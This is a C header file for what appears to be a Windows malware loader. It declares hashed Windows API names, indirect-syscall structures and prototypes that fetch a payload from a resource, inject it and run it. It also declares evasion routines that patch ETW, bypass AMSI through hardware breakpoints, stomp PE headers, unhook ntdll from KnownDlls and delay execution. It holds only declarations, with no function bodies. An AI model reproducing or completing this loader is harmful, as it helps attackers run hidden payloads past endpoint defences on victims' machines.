#ifndef COMMON_H
#define COMMON_H

#include <Windows.h>
#define DELAY

#define PAYLOAD_EXEC_DELAY                  0x0A
#define KEY_SIZE                            0x20
#define IV_SIZE                             0x10
#define STATUS_OBJECT_NAME_NOT_FOUND        0xC0000034
#define D3D11_SDK_VERSION                   ( 7 )

#define HASH_KEY                            0xCAFEBABE
#define MK_HASH(x)                          ( (x) ^ HASH_KEY )
#define SDBMHASH(STR)                       ( SDBMHashCI( (LPCSTR)(STR) ) ^ HASH_KEY )

#define NtOpenSectionSDBM                   0x089F15EB  
#define NtCreateThreadExSDBM				0x2D411241
#define NtMapViewOfSectionSDBM              0xFA663E8D  
#define NtProtectVirtualMemorySDBM          0x2677EA9D 
#define NtUnmapViewOfSectionSDBM            0x45E060D2  
#define NtAllocateVirtualMemorySDBM         0xE42F4877  
#define NtDelayExecutionSDBM                0xF6C39225  
#define NtCloseSDBM						    0xE40D952C
#define ntdlldll                            0x18D09AAA 
#define kernel32dll                         0x45805CCC  
#define kernelbasedll                       0xA899645A  
#define win32udll                               0x645F884E  


#define LoadLibraryWSDBM                    0x2E2AF15C  
#define LoadLibraryASDBM                    0x2E2AF172  
#define AddVectoredExceptionHandlerSDBM     0x70EB8FA0  
#define RemoveVectoredExceptionHandlerSDBM  0xF85F51DF  
#define CreateThreadpoolTimerSDBM                    0x8001C09D  
#define SetThreadpoolTimerSDBM                       0x2D5768E3  
#define WaitForSingleObjectSDBM                      0xD80C2FA5  
#define D3D11CreateDeviceSDBM                       0x36856079  

#define text_SDBM                                    0xB13D5E25
#define EtwEventWriteSDBM                            0xB5124B53
#define AmsiScanBufferSDBM                           0x18FE2961
#define amsidllSDBM                                  0x933C8206

typedef struct _NT_SYSCALL {
	DWORD   dwSSn;
	DWORD   dwSyscallHash;
	PVOID   pSyscallInstAddress;
} NT_SYSCALL, * PNT_SYSCALL;

typedef struct _MODULE_CONFIG {
	PDWORD      pdwArrayOfAddresses;
	PDWORD      pdwArrayOfNames;
	PWORD       pwArrayOfOrdinals;
	DWORD       dwNumberOfNames;
	ULONG_PTR   uModule;
	BOOLEAN     bInitialized;
} MODULE_CONFIG, * PMODULE_CONFIG;

typedef struct _NT_API {
	NT_SYSCALL  NtOpenSection;
	NT_SYSCALL  NtMapViewOfSection;
	NT_SYSCALL  NtProtectVirtualMemory;
	NT_SYSCALL  NtUnmapViewOfSection;
	NT_SYSCALL  NtAllocateVirtualMemory;
	NT_SYSCALL  NtDelayExecution;
	NT_SYSCALL	NtCreateThreadEx;
	NT_SYSCALL	NtClose;
	BOOL        bInit;
} NT_API, * PNT_API;




extern VOID     SetSSn(IN DWORD dwSSn, IN PVOID pSyscallInstAddress);
extern NTSTATUS NTAPI RunSyscall();

#define SET_SYSCALL(NtSys) ( SetSSn((DWORD)(NtSys).dwSSn, (PVOID)(NtSys).pSyscallInstAddress) )



UINT32      SDBMHashCI(LPCSTR cString);
UINT32      GenerateRandomInt();
VOID        Memcpy(IN PVOID pDestination, IN PVOID pSource, SIZE_T sLength);
VOID        Wcscat(IN WCHAR* pDest, IN WCHAR* pSource);  // ← aggiunta

HMODULE     GetModuleHandleH(IN UINT32 uModuleHash);
FARPROC     GetProcAddressH(IN HMODULE hModule, IN UINT32 uApiHash);

BOOL        InitDllsConfigStructs(OUT PMODULE_CONFIG pModuleConf, IN ULONG_PTR uBaseAddress);
BOOL		FetchWin32uSyscallInst(OUT PVOID* ppSyscallInstAddress);
BOOL        FetchNtSyscall(IN DWORD dwSysHash, OUT PNT_SYSCALL pNtSys);
BOOL        InitIndirectSyscalls(OUT PNT_API Nt);

VOID        SyncModuleState();
LPVOID      MapDllFromKnownDllDir(IN PWSTR szDllName);
LONG WINAPI VectoredExceptionHandler(PEXCEPTION_POINTERS pExceptionInfo);

BOOL    ProcessData(IN PBYTE pPayloadBuffer, IN SIZE_T sPayloadSize, OUT PBYTE* pInjectedPayload);
VOID    RunModule(IN PVOID pInjectedPayload);
BOOL    PatchEtw();
BOOL    HbpApply();
VOID    StompPeHeader(IN HMODULE hSelf);
VOID    Memset(IN PVOID pDest, IN BYTE bVal, IN SIZE_T sLen);
SIZE_T		StrlenA(LPCSTR str);
SIZE_T WcslenW(LPCWSTR str);
VOID    DelayExecution(IN FLOAT fMinutes);
VOID AddWin32uToIat();
BOOL GetResourcePayload(IN HMODULE hModule, IN WORD wResourceId, OUT PBYTE* ppResourceBuffer, OUT PDWORD pdwResourceSize);


#define GET_FILENAME(path) (_strrchr(path, '\\') ? _strrchr(path, '\\') + 1 : path)



#endif // COMMON_H